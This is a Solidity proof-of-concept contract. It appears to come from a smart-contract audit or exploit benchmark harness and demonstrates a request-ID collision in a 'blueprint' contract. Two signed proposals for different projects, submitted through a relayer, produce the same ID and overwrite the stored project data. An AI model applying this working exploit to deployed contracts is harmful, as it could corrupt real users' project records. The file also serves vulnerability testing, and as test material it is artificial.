// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L08_r2 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private constant RELAYER = address(0xBEEF);

    function _signProposal(bytes32 projectId, string memory rec, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        address signer = vm.addr(PK);
        _victim(signer);
        _attacker(RELAYER);
        _protocol(address(blueprint));

        bytes32 projectId1 = bytes32(uint256(1));
        bytes32 projectId2 = bytes32(uint256(2));
        string memory rec = "recParam";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        bytes memory sig1 = _signProposal(projectId1, rec, url1);
        bytes memory sig2 = _signProposal(projectId2, rec, url2);

        vm.prank(RELAYER);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(projectId1, rec, url1, sig1);

        vm.prank(RELAYER);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(projectId2, rec, url2, sig2);

        // requestID omits projectId and serverURL, so both distinct projects collide
        assertEq(req1, req2, "proposal request IDs collide");
        assertEq(blueprint.getLatestProposalRequestID(signer), req1, "latest pointer overwritten");

        (, bytes32 stored1,) = blueprint.getProjectInfo(projectId1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(projectId2);
        assertEq(stored1, stored2, "two distinct projects share one requestID");
    }
}
